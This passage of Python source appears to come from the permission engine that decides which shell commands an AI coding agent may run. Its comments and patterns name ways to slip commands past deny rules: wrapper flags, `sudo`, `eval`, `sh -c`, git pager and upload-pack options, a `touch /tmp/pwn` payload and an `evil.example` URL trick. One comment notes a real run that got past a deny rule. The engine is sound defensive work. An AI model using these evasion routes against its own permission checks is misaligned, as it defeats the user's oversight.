            continue
        if command.startswith("<<<", i):
            out.append("<<<"); i += 3
            continue
        opener = _scan.heredoc_opener(command, i) if command.startswith("<<", i) else None
        if opener is not None:
            bodies.append(opener[1:]); out.append(command[i:opener[0]]); i = opener[0]
            continue
        if c == "\n" and bodies:
            k = i + 1
            for delim, strip_tabs in bodies:
                k = _scan.heredoc_body_end(command, k, delim, strip_tabs)
            bodies.clear()
            out.append(command[i:k]); i = k
            continue
        out.append(c); i += 1
    return "".join(out)


def _loose_bash_pieces(command: str) -> list:
    """3.6.0.46 (perms:P1): the line cut at every `;`/`&`/`|`/newline, quotes
    and groups ignored -- the fail-closed reading of a line whose scan ends
    with a quote or group still open."""
    return [p.strip() for p in re.split(r"(?<![<>])&(?!>)|[;|\n]", command) if p.strip()]


_BACKSLASH_PAIR_RE = re.compile(r"\\(.)", re.S)  # a backslash and the character it escapes, in one pass


def _deny_segments(command: str, _joined: bool = False) -> list:
    """3.6.0.46 (perms:P1): what a deny/ask rule (and a Read/Edit path rule)
    is tried on -- bash's own segments, then the same line cut inside every
    group too, then (when something is still open at the end) the loose
    pieces. Only ever adds candidates."""
    segs, unclosed, _ansi = _split_bash(command, opener_scan=True)
    flat, flat_open, _ansi = _split_bash(command, opener_scan=True, groups=False)
    out = list(segs)
    for s in flat + (_loose_bash_pieces(command) if unclosed or flat_open else []):
        if s not in out:
            out.append(s)
    if not _joined and "\\\n" in command:  # round two (M6): bash drops a backslash-newline before it reads words
        joined = _BACKSLASH_PAIR_RE.sub(lambda m: "" if m.group(1) == "\n" else m.group(0), command)  # `tou\<nl>ch`
        out.extend(s for s in _deny_segments(joined, True) if s not in out)
    for s in list(out):  # round two: `$(true)rm x`, `` `true` rm x ``: an empty expansion first, bash runs the rest
        k = 0
        while s.startswith(("$(", "${", "`"), k) and _scan.expansion_end(s, k) != -1:
            k = _scan.expansion_end(s, k)
        if k and s[k:].strip() and s[k:].strip() not in out:
            out.append(s[k:].strip())
    return out


def extract_subshell_bodies(command: str) -> list:
    """Every `$( ... )` and `` ` ... ` `` span's INNER text (DENY/ASK also
    scan these, per D-CFG: "raw + normalised + subshell bodies are all
    checked, one hit fires"). Quote- and comment-aware (review item 20):
    a `$(` inside single quotes or after `#` runs nothing; inside double
    quotes it still runs. Nested spans are included."""
    return _scan.span_bodies(command)[0]


# ALLOW-only normalization: these wrap a real command without changing
# WHAT it does from a permission standpoint, so an allow rule for the
# inner command should still fire; sudo/doas/pkexec/env/eval are NEVER
# stripped (D-CFG: escalation/re-exec wrappers must not be transparent to
# the matcher).
_WRAPPER_CMDS = frozenset({"timeout", "time", "nice", "nohup", "stdbuf", "command",
                            "builtin", "noglob", "nocorrect", "setsid", "ionice", "xargs"})
_WRAPPER_TAKES_VALUE = frozenset({"timeout", "nice", "ionice"})
_ENV_KEEP_RE = re.compile(
    r"^(PATH|LD_[A-Z_]*|DYLD_[A-Z_]*|BASH_ENV|ENV|ZDOTDIR|HOME|SHELL|IFS|PS4|PROMPT_COMMAND|CDPATH|GIT_[A-Z_]*)$"
)
_ENV_ASSIGN_RE = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*)=\S*(?:\s+(.*))?$")
# 3.6.0.46 r2 (item 5): words from which git or gh takes a program to run (a browser, an askpass, a config folder
# that names one, a forced terminal that starts gh's pager); kept only before a git or gh command
_ENV_KEEP_GIT_RE = re.compile(
    r"^(BROWSER|GH_BROWSER|GH_CONFIG_DIR|GH_FORCE_TTY|SSH_ASKPASS|SSH_ASKPASS_REQUIRE|XDG_CONFIG_HOME)$"
)


def strip_wrappers_and_env(segment: str) -> str:
    """ALLOW-matching normalization only: repeatedly drop a leading
    wrapper command (and, for timeout/nice/ionice, its one value token) and
    a leading `NAME=value` env assignment UNLESS NAME is in the "load
    bearing" keep-list."""
    seg = segment.strip()
    changed = True
    while changed:
        changed = False
        m = _ENV_ASSIGN_RE.match(seg)
        if m and not _ENV_KEEP_RE.match(m.group(1)) and not (
                _ENV_KEEP_GIT_RE.match(m.group(1)) and _is_git_segment(m.group(2) or "", ("git", "gh"))):
            seg = (m.group(2) or "").strip()
            changed = True
            continue
        try:
            tokens = shlex.split(seg, posix=True)
        except ValueError:
            tokens = seg.split()
        if not tokens:
            break
        first = tokens[0]
        if first in _WRAPPER_CMDS:
            rest = seg[len(first):].lstrip()
            if first in _WRAPPER_TAKES_VALUE:
                m2 = re.match(r"^(-\S+|\S+)\s+(.*)$", rest)
                if m2:
                    rest = m2.group(2)
            seg = rest.strip()
            changed = True
    return seg


# DENY/ASK-only candidate normalization (finding 1): unlike
# strip_wrappers_and_env above, this strips EVERY leading `NAME=value`
# (no keep-list -- a deny rule must not be defeated by a harmless-looking
# `PATH=`/`GIT_*=` prefix) and treats sudo/doas/env as ordinary wrappers
# too (a deny rule must still catch what actually runs underneath an
# escalation/re-exec wrapper, the opposite of ALLOW's own safety
# reasoning). Quote-aware (shlex) so `FOO="a b" rm -rf x` strips the whole
# `FOO=a b` token as one unit; the rebuilt, space-joined result also
# collapses any run of whitespace to one space (binary sec.4).
_ENV_ASSIGN_ANY_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
_DENY_STRIP_WRAPPERS = _WRAPPER_CMDS | frozenset({"sudo", "doas", "env"}) | _ps.EXTRA_WRAPPERS


def _tokenize_loose(segment: str) -> list:
    try:
        return shlex.split(segment, posix=True)
    except ValueError:
        return segment.split()


# finding 2: per-wrapper options that CONSUME a separate value token.
# A shared set would mis-eat (`env -i rm`'s `-i` is valueless, but a
# generic "-i takes a value" rule swallowed the `rm` itself).
_WRAPPER_VALUE_OPTS = {
    "timeout": {"-s", "-k", "--signal", "--kill-after"},
    "time": {"-f", "-o", "--format", "--output"},
    "nice": {"-n", "--adjustment"},
    "ionice": {"-c", "-n", "--class", "--classdata"},
    "sudo": {"-u", "-g", "-p", "-D", "-R", "-r", "-t", "-h", "-C", "-T", "-U", "--user", "--group",
             "--chdir", "--role", "--type", "--host", "--other-user", "--close-from", "--command-timeout"},
    "doas": {"-u"},
    "env": {"-u", "--unset", "-C", "--chdir"},
    # review item 3: `-o` (--open-tty) takes NO value; -n/-L/-s/-d/-a/-E do.
    "xargs": {"-I", "-P", "-n", "-L", "-s", "-d", "-a", "-E", "--replace", "--max-procs", "--max-args",
              "--max-lines", "--max-chars", "--arg-file", "--delimiter", "--eof"},
    "stdbuf": {"-i", "-o", "-e", "--input", "--output", "--error"},
    **_ps.EXTRA_WRAPPER_VALUE_OPTS,
}


def strip_wrappers_and_env_for_deny(segment: str) -> str:
    """DENY/ASK candidate normalization -- see module comment above.

    vibes/review.md finding 2: wrapper FLAGS are stripped too. The old
    "pop the wrapper, pop one value" loop left `nice -n 5 rm` as `5 rm`,
    `timeout -s KILL 5 rm` as `KILL 5 rm` and `sudo -u root rm` as
    `root rm` -- the leading positional defeats every prefix rule. After a
    wrapper pop, its option cluster is dropped (each option, plus the
    value token of a value-taking option per _WRAPPER_VALUE_OPTS, plus
    timeout/nice's bare numeric duration/priority) so the REAL command
    surfaces. This only ever ADDS deny candidates -- it can make a deny
    rule fire sooner, never silence one."""
    return " ".join(_deny_tokens(segment))


def _deny_tokens(segment: str) -> list:
    """The token list behind `strip_wrappers_and_env_for_deny` (quoted
    words stay whole, so a `sh -c 'rm x'` payload survives intact)."""
    tokens = _tokenize_loose(segment.strip())
    changed = True
    while changed and tokens:
        changed = False
        if _ENV_ASSIGN_ANY_RE.match(tokens[0]):
            tokens.pop(0)
            changed = True
            continue
        # finding 12: compound-statement words (`then rm x`, `do rm $f`,
        # `! rm x`, `case a in a) rm x`) are not the command either.
        if tokens[0] in _ps.CONTROL_WORDS:
            tokens.pop(0)
            changed = True
            continue
        if _ps.strip_case_prefix(tokens):
            changed = True
            continue
        if tokens[0] in _DENY_STRIP_WRAPPERS:
            wrapper = tokens.pop(0)
            value_opts = _WRAPPER_VALUE_OPTS.get(wrapper, frozenset())
            seen_opts = set()
            while tokens and tokens[0].startswith("-") and tokens[0] != "-":
                opt = tokens.pop(0)
                base_opt = opt.split("=", 1)[0]
                seen_opts.add(base_opt)
                if (opt in value_opts or base_opt in value_opts) and tokens \
                        and "=" not in opt:
                    tokens.pop(0)
            if wrapper in _ps.NUMERIC_AFTER_OPTS and tokens \
                    and _ps.NUMERIC_ARG_RE.fullmatch(tokens[0]):
                tokens.pop(0)
            positional = _ps.EXTRA_WRAPPER_POSITIONAL.get(wrapper, 0)
            if positional and not (seen_opts & _ps.POSITIONAL_SKIPPED_BY.get(wrapper, set())):
                del tokens[:positional]
            changed = True
    return tokens


def _segment_payloads(seg: str) -> list:
    """Command text one segment hands on to be run: wrapper `-c` strings
    and exec arguments (perm_shell.payload_strings), the `-c STRING` of a
    shell (`sh -c`, `sudo bash -lc`), and `eval`'s joined arguments (review
    item 16). Literal text only, matched against the user's own rules."""
    out = list(_ps.payload_strings(seg))
    tokens = _deny_tokens(seg)
    out += _words.shell_c_payloads(tokens)  # 3.6.0.48: also behind `-eo pipefail`, `--rcfile FILE` (perm_words)
    if len(tokens) > 1 and tokens[0] == "eval":
        out.append(" ".join(tokens[1:]))
    return out


def _extract_group_bodies(command: str) -> list:
    """vibes/review.md finding 2: the INNER text of every parenthesised
    subshell `( ... )`, brace group `{ ...; }` and process substitution
    `<(...)`. `extract_subshell_bodies` above only covers `$(...)` and
    backticks -- a deny rule on `rm` never saw `( rm -rf x )`,
    `{ rm x; }` or `<(rm x)` because those parentheses are grouped, not
    command-substituted, and the group's own text was never a candidate.
    Review item 20: parentheses/braces inside a quoted string or a `#`
    comment are text, not a group; nested groups are included."""
    return _scan.span_bodies(command)[1]


def _basename_forms(segment: str) -> list:
    """finding 2: `> "/bin/rm -rf /"` style candidates with the command's
    PATH reduced to its basename, so a deny rule `Bash(rm:*)` also fires
    on `/bin/rm`, `./scripts/rm`, `/usr/bin/env rm`... The full-path
    segment remains a candidate too; these only ever add candidates.

    The first form is the earlier one: the path's last part as written. 3.6.0.44 adds beside it the same without
    `.exe` (`.cmd`, `.bat`, `.com`), because a program is the same program with that ending, and on Windows each of
    the two with the program's name in lower case, because a file name is the same name there in any case (the
    arguments stay as written). A real run on 3.6.0.43's tag ran `'C:\\...\\python.exe' -m unittest` past a deny rule
    on `python`: the candidate was `python.exe -m unittest`, and a prefix rule needs the name followed by a space.
    The earlier form is never replaced: a rule that names the program with its ending (`Bash(python.exe:*)`) or with
    a capital letter (`Bash(Rscript:*)`) meets it as before."""
    try:
        tokens = _tokenize_loose(segment.strip())
    except Exception:
        return []
    if not tokens:
        return []
    first = tokens[0].replace("\\", "/").rstrip("/")
    base = first.rsplit("/", 1)[-1] if "/" in first else tokens[0]
    names = [base, _EXE_EXT_RE.sub("", base)]
    if os.name == "nt":
        names += [n.lower() for n in list(names)]
    out: list = []
    for name in names:
        if not name or name == tokens[0]:
            continue
        form = " ".join([name] + tokens[1:])
        if form not in out:
            out.append(form)
    return out


def _is_opaque_reexec(command: str) -> bool:
    """finding 2: any segment whose effective command re-executes a shell
    (`eval`, or `sh|bash|zsh|dash|ksh -c`) -- its argument is a STRING the
    engine cannot scan, so nothing about it can be checked against the
    deny rules."""
    for seg in split_bash_segments(command):
        stripped = strip_wrappers_and_env_for_deny(seg)
        tokens = _tokenize_loose(stripped)
        if not tokens:
            continue
        head = tokens[0]
        if head == "eval":
            return True
        if _other_shell_opaque(stripped):  # 3.6.0.48 review (bash-rules#9): `powershell -c "iex ..."`, as there
            return True
        if head in ("sh", "bash", "zsh", "dash", "ksh") and tokens[1:2] == ["-c"]:
            return True
        # finding 53 (3.3.11.0 security review H1): every interpreted
        # language's one-shot code flag whose argument is a string this
        # engine cannot scan, so nothing about it can be checked against
        # the deny rules.  python3 -c, perl -e, ruby -e, node -e, php -r, lua -e.
        _INTERP_FLAG = {"python": "-c", "python2": "-c", "python3": "-c",
                         "perl": "-e", "perl5": "-e",
                         "ruby": "-e", "lua": "-e",
                         "node": "-e", "nodejs": "-e",
                         "php": "-r", "pypy": "-c", "pypy3": "-c"}
        if head in _INTERP_FLAG and tokens[1:2] == [_INTERP_FLAG[head]]:
            return True
        # finding 12: `bash -lc '...'` (clustered flags) and a script fed on
        # stdin (`sh <<EOF`, `sh <<< 'rm x'`, `... | sh`) are the same
        # opaque string; so is `exec`/`watch` reaching a shell through the
        # wrapper strip above (head is already the shell here).
        if head in ("sh", "bash", "zsh", "dash", "ksh"):
            if any(re.fullmatch(r"-[A-Za-z]*c[A-Za-z]*", t) for t in tokens[1:3]) or _words.shell_c_payloads(tokens):
                return True  # 3.6.0.48 (the pre-release reading): a `-c` behind `-eo pipefail` or `--rcfile FILE` too
            if any(t.startswith("<<") for t in tokens[1:]) or "-s" in tokens[1:2]:
                return True
            if len(tokens) == 1:  # a bare shell reads its script from stdin
                return True
            # finding 53 (H2): any remaining non-option argument is a
            # script file whose content the engine cannot scan, defeating
            # every deny rule the same way a -c payload does.
            if len(tokens) > 1 and not tokens[1].startswith("-"):
                return True
    return False


def _collapse_ws(s: str) -> str:
    return re.sub(r"\s+", " ", s).strip()


# ---- read-only Bash whitelist [bin sec.3] ---------------------------------

_RO_ANY_ARGS = frozenset({
    "ls", "cat", "head", "tail", "wc", "stat", "grep", "egrep", "fgrep", "diff", "du", "df",
    "echo", "strings", "hexdump", "od", "nl", "cut", "column", "tr", "tac", "rev", "cmp",
    "basename", "dirname", "realpath", "readlink", "sha256sum", "sha1sum", "md5sum", "cd", "pwd", "which",
    # finding 12: the rest of [bin sec.3]'s "any arguments" read-only list,
    # ported literally.
    "cal", "uptime", "id", "uname", "free", "nproc", "locale", "groups",
    "paste", "fold", "expand", "unexpand", "fmt", "comm", "numfmt",
    "true", "false", "sleep", "type", "expr", "seq", "tsort", "pr",
})
# finding 12: subcommands that are read-only ONLY without a mutating flag
# (an allowlist-of-flags would be more precise but the binary facts doc
# doesn't enumerate every one; these deny-lists cover the verified
# exploits -- `git branch -D`, `git diff --output=`, `find -fprint`).
_GIT_BRANCH_UNSAFE = frozenset({
    "-d", "-D", "--delete", "-m", "-M", "--move", "-c", "-C", "--copy",
    "-u", "--set-upstream-to", "--unset-upstream", "--edit-description", "--create-reflog",
})
_GIT_OUTPUT_FLAG_RE = re.compile(r"^--output(=.*)?$")
# vibes/review.md finding 5: `git grep -O<cmd>` / --open-files-in-pager run
# an arbitrary PAGER command -- never read-only, in any mode.
_GIT_PAGER_FLAG_RE = re.compile(r"^(?:-O|--open-files-in-pager)(?:[=].*)?$")
_GIT_PAGER_FLAG_PREFIX = ("-O", "--open-files-in-pager")
_FIND_UNSAFE = frozenset({"-exec", "-delete", "-execdir", "-ok", "-okdir", "-fprint", "-fprint0", "-fprintf", "-fls"})
_RO_GIT_BARE = frozenset({
    "diff", "log", "show", "shortlog", "reflog", "ls-remote", "status", "blame", "ls-files",
    "merge-base", "rev-parse", "rev-list", "describe", "cat-file", "for-each-ref",
    "grep",
})
# 3.6.0.46 r2 (R1/R2): the read-only subcommands that contact no remote (ls-remote and remote do)
_GIT_LOCAL_SUBS = (_RO_GIT_BARE - {"ls-remote"}) | {"config", "stash", "worktree", "branch", "tag"}


def _is_junction(path) -> bool:
    """3.6.0.48 (the pre-release reading): a Windows junction. `os.path.isjunction` is Python 3.12's; on 3.10 and
    3.11 the reparse tag of the name itself says it (before, a junction read as the folder it points to there)."""
    probe = getattr(os.path, "isjunction", None)
    try:
        if probe is not None:
            return bool(probe(str(path)))
        return getattr(os.lstat(str(path)), "st_reparse_tag", 0) == 0xA0000003  # IO_REPARSE_TAG_MOUNT_POINT
    except OSError:
        return False


def _git_remote_contacts(rest: list) -> bool:
    """3.6.0.46 r3: `git remote REST` may contact the remote. Only the listing forms contact none: bare
    `git remote`, `-v`/`--verbose`, and `show` with `-n` (before any `--`); show, update, prune, add, ... and
    any word Halo does not know here count as a contact."""
    i = 0
    while i < len(rest) and rest[i] in ("-v", "--verbose"):
        i += 1
    if i == len(rest):
        return False
    if rest[i] != "show":
        return True
    after = rest[i + 1:]
    return "-n" not in (after[:after.index("--")] if "--" in after else after)


# 3.6.0.46 (perms:P3): the long options of a read-only git subcommand that run a program. These subcommands read
# their options with git's parse-options, which takes any unambiguous prefix of a long option (`--upl=`, `--open=`)
_GIT_PROGRAM_LONG_OPTS = {"ls-remote": ("upload-pack", "exec"), "grep": ("open-files-in-pager",)}


def git_long_option_runs_program(sub: str, token: str) -> bool:
    """3.6.0.46 (perms:P3): `token` is, as git reads it, a long option of `git <sub>` that runs a program --
    `git ls-remote --upload-pack=<cmd>` (and its hidden twin `--exec`), `git grep --open-files-in-pager=<cmd>` --
    spelled in full or by any abbreviation git takes (`--upl=`, `--u`, `--exe`, `--open=`, `--op`)."""
    name = token[2:].split("=", 1)[0] if token.startswith("--") else ""
    return bool(name) and any(opt.startswith(name) for opt in _GIT_PROGRAM_LONG_OPTS.get(sub, ()))


def git_ls_remote_runs_program(token: str) -> bool:
    """3.6.0.46 (perms:P3): `git ls-remote --upload-pack=<cmd>` (and its hidden twin `--exec`) runs <cmd>; git takes
    any unambiguous abbreviation (`--upl=`, `--u`, `--exe`) and the value glued or as the next word."""
    return git_long_option_runs_program("ls-remote", token)


def _git_read_only(tokens: list) -> bool:
    if len(tokens) < 2:
        return False
    sub = tokens[1]
    rest = tokens[2:]
    if sub == "config":
        return "--get" in rest
    if sub == "stash" and not (rest and rest[0] in ("list", "show")):  # 3.6.0.46 r2 item 6: the checks below too
        return False
    if sub == "worktree":
        return len(rest) >= 1 and rest[0] == "list"
    if sub == "remote":
        # finding 12: bare `git remote` (list) or `git remote show <name>`
        # only -- add/remove/rename/set-url/prune/... all mutate.
        # 3.6.0.46 r4: git takes `-v` / `--verbose` BEFORE the subcommand (`git remote -v set-url origin <url>`),
        # so the subcommand is the first word after them, not the first word after `remote`.
        i = 0
        while i < len(rest) and rest[i] in ("-v", "--verbose"):
            i += 1
        return i == len(rest) or rest[i] == "show"
    # vibes/review.md finding 5: `branch`/`tag` are read-only ONLY in
    # their LIST forms (`git branch`, `git branch -l [pattern]`,
    # `git tag -l ...`). The old "no unsafe flag" test still allowed
    # `git branch <name>` (CREATES a branch) and `git tag -d <tag>`
    # (DELETES one).
    if sub == "branch":
        return not rest or rest[0] in ("-l", "--list")
    if sub == "tag":
        return not rest or rest[0] in ("-l", "--list")
    # 3.6.0.46 (perms:P7): `reflog expire|delete|drop` erase recovery data; every other form only shows
    if sub == "reflog" and rest and rest[0] in ("expire", "delete", "drop"):
        return False
    if any(git_long_option_runs_program(sub, t) for t in rest):  # 3.6.0.46 perms:P3: ls-remote, grep
        return False
    if sub in _RO_GIT_BARE or sub == "stash":
        if any(_GIT_PAGER_FLAG_RE.match(t) for t in rest):
            return False
        # finding 5: `-O<cmd>` also arrives glued to its value (`-Oless`,
        # `-O"touch /tmp/pwn"`) after shlex -- catch the prefix form too.
        if any(t.startswith(_GIT_PAGER_FLAG_PREFIX) for t in rest):
            return False
        if sub == "grep" and any(_git_grep_short_flags_open_pager(t) for t in rest):  # 3.6.0.46 r2 item 2
            return False
        # finding 54 (3.3.11.0 security review M3): --ext-diff runs the
        # configured diff driver, which is arbitrary code -- never read-only,
        # in any mode.
        if any(t == "--ext-diff" for t in rest):
            return False
        return not any(_GIT_OUTPUT_FLAG_RE.match(t) for t in rest)
    return False


def _git_grep_short_flags_open_pager(token: str) -> bool:
    """3.6.0.46 r2 (item 2): a word of git grep's short flags (`-iO<cmd>`, `-nO`) that reaches `-O`: parse-options
    reads the flags one by one, and `-O` takes the rest of the word as the program that opens the files; a flag
    that takes a value (-e -f -A -B -C -m) takes the rest of the word first."""
    if not token.startswith("-") or token.startswith("--"):
        return False
    for ch in token[1:]:
        if ch == "O":
            return True
        if ch in "efABCm":
            return False
    return False


def _gh_read_only(tokens: list) -> bool:
    if any(_gh_opens_browser(t, tokens[1:3] != ["run", "list"]) for t in tokens[3:]):
        return False  # review own-git#3: `--web` / `-w` starts the user's browser
    if len(tokens) >= 2 and tokens[1] == "search":
        return True
    if tokens[1:3] == ["auth", "status"] and any(_gh_shows_token(t) for t in tokens[3:]):
        return False  # 3.6.0.46 (perms:P7): `-t` / `--show-token` prints the token
    return len(tokens) >= 3 and (tokens[1], tokens[2]) in _RO_GH_TWO_WORD


def _gh_opens_browser(token: str, short_w: bool) -> bool:
    """`--web`, or `-w` in a cluster of short flags (`-cw`) where `-w` is `--web` (`gh run list -w` is a workflow);
    a flag that takes a value takes the rest of the cluster (`-Rowner/www`)."""
    if token == "--web" or token.startswith("--web="):
        return True
    if short_w and token.startswith("-") and not token.startswith("--"):
        for ch in token[1:]:
            if ch == "w":
                return True
            if ch in "AaBbHjLlmqRrSst":
                return False
    return False


def _gh_shows_token(token: str) -> bool:
    if token == "--show-token" or token.startswith("--show-token="):
        return True
    if token.startswith("-") and not token.startswith("--"):
        for ch in token[1:]:  # a cluster of short flags (`-at`); `-h` takes the rest as its value
            if ch == "t":
                return True
            if ch == "h":
                return False
    return False


_RO_GH_TWO_WORD = frozenset({
    ("pr", "view"), ("pr", "list"), ("pr", "diff"), ("pr", "checks"), ("pr", "status"),
    ("issue", "view"), ("issue", "list"), ("issue", "status"), ("repo", "view"),
    ("run", "list"), ("run", "view"), ("auth", "status"), ("release", "list"), ("release", "view"),
    ("workflow", "list"), ("workflow", "view"), ("label", "list"),
})


def is_read_only_bash_segment(segment: str) -> bool:
    """A single (already `;`/`&&`/`|`/...-split) segment, with NO
    redirection and NO subshell of its own, whose command is on the
    read-only whitelist (git/gh need a subcommand+safe-flag check; `find`
    needs no `-exec`/`-delete`/`-fprint*`). finding 12: `tokens[0]` must be
    a BARE name with no path separator -- a same-named LOCAL script
    (`./scripts/cat --wipe`) is never treated as the real system binary
    just because its basename matches one."""
    if any(tok in segment for tok in (">", "<", "$(", "`")):
        return False
    # 3.6.0.46 (perms:P1): a segment that still holds a separator (inside a
    # group, or one the split could not read) or an open quote is no one
    # read-only command; and shlex does not read bash's `$'..'` (below)
    pieces, unclosed, ansi = _split_bash(segment, groups=False)
    if unclosed or len(pieces) > 1:
        return False
    try:
        tokens = shlex.split(segment, posix=True)
    except ValueError:
        return False
    if not tokens:
        return False
    raw0 = tokens[0]
    if "/" in raw0 or "\\" in raw0:
        return False
    cmd = raw0.lower()
    cmd = _EXE_EXT_RE.sub("", cmd) if os.name == "nt" else cmd
    if cmd in ("pwd", "whoami", "alias") and len(tokens) == 1:
        return True
    if cmd in _RO_ANY_ARGS:
        return True
    if ansi:  # `find . $'-delete'`: no subcommand or flag check can trust shlex's words
        return False
    if cmd == "git":
        return _git_read_only(tokens)
    if cmd == "gh":
        return _gh_read_only(tokens)
    if cmd == "find":
        return not any(t in _FIND_UNSAFE for t in tokens)
    return False


# ---- WebFetch domain matching [bin sec.5] ---------------------------------

def domain_rule_matches(rule_value: str, url: str) -> bool:
    """`domain:*` matches all; `domain:*.x` -> subdomains of x only (not x
    itself); a bare `*` inside becomes `[^.:]*`; case-insensitive; host
    lowercased, trailing dots stripped."""
    if not rule_value.startswith("domain:"):
        return False
    pattern = rule_value[len("domain:"):].strip().lower()
    from urllib.parse import urlparse
    parsed = urlparse(url)
    host = (parsed.hostname or "").lower().rstrip(".")
    if not host or parsed.scheme.lower() not in ("http", "https"):  # 3.6.0.46 LF-1: never file://localhost/...
        return False
    if "\\" in parsed.netloc:  # 3.6.0.46 LF-1 (r2): a browser reads `\` as `/`: `http://evil.example\@localhost/`
        return False
    if pattern == "*":
        return True
    if pattern.startswith("*."):
        suffix = pattern[2:]
        rx = re.compile(r"^(?:[^.:]+\.)+" + re.escape(suffix) + r"$")
        return bool(rx.match(host))
    rx = re.compile("^" + re.escape(pattern).replace(r"\*", "[^.:]*") + "$")
    return bool(rx.match(host))


def bash_allow_matches(command: str, allow_rules: list, *, git_read_only: bool = True) -> bool:
    """EVERY segment must match an allow rule OR the read-only whitelist
    (D-CFG). Returns a plain bool -- a segment satisfied ONLY by the
    whitelist (no allow rule ever needed to fire) must still count as a
    pass, so this can never be "no rule matched" == None/falsy-by-Rule;
    only a real per-segment FAILURE is falsy. `git_read_only=False`
    (3.6.0.46 perms:P5: the repository's config runs a program): a git
    segment needs a rule.

    3.6.0.46 round three (A-allow): EVERY command of the line -- each segment of the opener-scan split (a command
    after a here-document's opener on its line, and the lines after its body, are segments of their own), and each
    command inside a segment's `$( )`, backquotes, `<( )`, `>( )`, `( )` and `{ ; }`, to any depth -- passes as a
    segment passes. Inside a substitution a `cat` (or nothing) that reads a here-document, with no other word or
    redirect on its line, is text; an unquoted body's own substitutions still count.

    Round four (B-card): an exact rule that names a whole line of ONE command (one segment, nothing left open)
    allows it without its bodies being read, as on 3.6.0.45 (`Bash(echo $(date +%F))`); only a line with no `;`, `&`,
    `|` or newline anywhere, quotes included, so that no reading, 3.6.0.45's included, sees two commands in it."""
    segments, unclosed, _ansi = _split_bash(command, opener_scan=True, heredocs=True)
    if len(segments) == 1 and not unclosed and len(_loose_bash_pieces(command)) == 1:
        normalized = strip_wrappers_and_env(segments[0])
        if any(r.kind == "exact" and _pattern_matches_text("exact", r.value, normalized) for r in allow_rules):
            return True
    return _allow_covers(command, allow_rules, git_read_only, 0)


_ALLOW_DEPTH = 16  # round three: commands nested deeper than this are never covered by an allow rule (asked)


def _allow_covers(text: str, allow_rules: list, git_read_only: bool, depth: int) -> bool:
    segments, unclosed, _ansi = _split_bash(text, opener_scan=True, heredocs=True)
    if not segments:
        return False
    for seg in segments + (_loose_bash_pieces(text) if unclosed else []):  # 3.6.0.46 perms:P1
        if depth and _heredoc_text_only(seg):
            continue
        normalized = strip_wrappers_and_env(seg)
        if (is_read_only_bash_segment(normalized) or is_read_only_bash_segment(seg)) and \
                (git_read_only or not _is_git_segment(seg, ("git", "gh"))):
            continue
        first_line = normalized.split("\n", 1)[0].rstrip()  # round three: `sh` + the here-document body after it
        matched = False
        for rule in allow_rules:
            if rule.kind not in ("exact", "prefix", "glob"):
                continue
            if _pattern_matches_text(rule.kind, rule.value, normalized) or \
                    (rule.kind != "glob" and "\n" in normalized and first_line == rule.value):
                matched = True
                break
        if not matched:
            return False
    for seg in segments:  # round three: the commands inside it
        subs, groups = _scan.span_bodies(seg, nested=False, commands_only=True)
        for body in subs + groups:
            if depth >= _ALLOW_DEPTH or not _allow_covers(body, allow_rules, git_read_only, depth + 1):
                return False
    return True


def _allow_wants(text: str, git_read_only: bool, depth: int, out: list) -> None:
    """round four (B-card): appends to `out`, in `_allow_covers`' order and without repeats, every command of `text`
    that `_allow_covers` wants an allow rule for (one that does not only read) -- the same split, the same bodies,
    the same here-document text and the same depth limit. For the ask card's suggestion only: no decision."""
    segments, unclosed, _ansi = _split_bash(text, opener_scan=True, heredocs=True)
    for seg in segments + (_loose_bash_pieces(text) if unclosed else []):
        if depth and _heredoc_text_only(seg):
            continue
        normalized = strip_wrappers_and_env(seg)
        if (is_read_only_bash_segment(normalized) or is_read_only_bash_segment(seg)) and \
                (git_read_only or not _is_git_segment(seg, ("git", "gh"))):
            continue
        if seg not in out:
            out.append(seg)
    if depth >= _ALLOW_DEPTH:  # deeper commands are asked whatever the rules
        return
    for seg in segments:
        subs, groups = _scan.span_bodies(seg, nested=False, commands_only=True)
        for body in subs + groups:
            _allow_wants(body, git_read_only, depth + 1, out)


def _heredoc_text_only(seg: str) -> bool:
    """round three (A-allow): `cat <<EOF` (or `<<EOF` alone) and its body, nothing else on the opener's line."""
    head = seg.split("\n", 1)[0]
    rest, i, found = [], 0, False
    while i < len(head):
        if head.startswith("<<", i) and not head.startswith("<<<", i):
            opener = _scan.heredoc_opener(head, i)
            if opener is None:
                return False
            found, i = True, opener[0]
            rest.append(" ")
            continue
        rest.append(head[i])
        i += 1
    return found and "\n" in seg and "".join(rest).split() in ([], ["cat"])


def bash_deny_or_ask_matches(command: str, rules: list) -> Optional["Rule"]:
    """RAW command + every raw/normalised segment + every subshell body are
    ALL checked; one hit fires (D-CFG). finding 1: every candidate is also
    whitespace-collapsed (a double space must not defeat a prefix match),
    and the wrapper/env-stripped candidate uses the DENY-only stripper
    (strips every `NAME=value`, no keep-list, and sudo/doas/env too --
    never the ALLOW-only `strip_wrappers_and_env`).

    vibes/review.md finding 2: also checked now -- every GROUP body
    (`( ... )`, `{ ...; }`, `<( ... )`), the basename-first form of every
    segment (`/bin/rm` -> `rm`), and the flag-stripped wrapper form (see
    strip_wrappers_and_env_for_deny). All of these only ADD candidates:
    a deny rule can fire sooner, never be silenced."""
    candidates = [_collapse_ws(command)]
    bodies: list = []
    # review item 1: the opener-scan split (a command after a heredoc
    # opener on the same line is its own segment); review item 20: span
    # bodies are read per segment, quote- and comment-aware.
    for seg in _deny_segments(command):  # 3.6.0.46 perms:P1
        candidates.append(_collapse_ws(seg))
        candidates.append(strip_wrappers_and_env_for_deny(seg))
        for b in _basename_forms(seg):
            candidates.append(_collapse_ws(b))
        candidates.extend(_extra_deny_candidates(seg))
        subs, groups = _scan.span_bodies(seg, case_rests=True)  # round three (M3): a case pattern's `)`
        bodies.extend(subs + groups)
    # 3.6.0.46 round two: the whole line's spans too -- 3.6.0.45 read a `{ ..; }` anywhere in a line as a group
    # (`echo { rm x; }`), so its body was a candidate; it still is (only adds, never looser than 3.6.0.45)
    subs, groups = _scan.span_bodies(command, case_rests=True)
    bodies.extend(b for b in subs + groups + _array_heredoc_bodies(command) if b not in bodies)
    for body in bodies:
        candidates.append(_collapse_ws(body))
        stripped = strip_wrappers_and_env_for_deny(body)
        if stripped and stripped != body:
            candidates.append(_collapse_ws(stripped))
        for b in _basename_forms(body):
            candidates.append(_collapse_ws(b))
        # finding 2 (follow-up): a body is a whole mini-command --
        # `$(true; rm x)`'s body "true; rm x" needs its own segment split
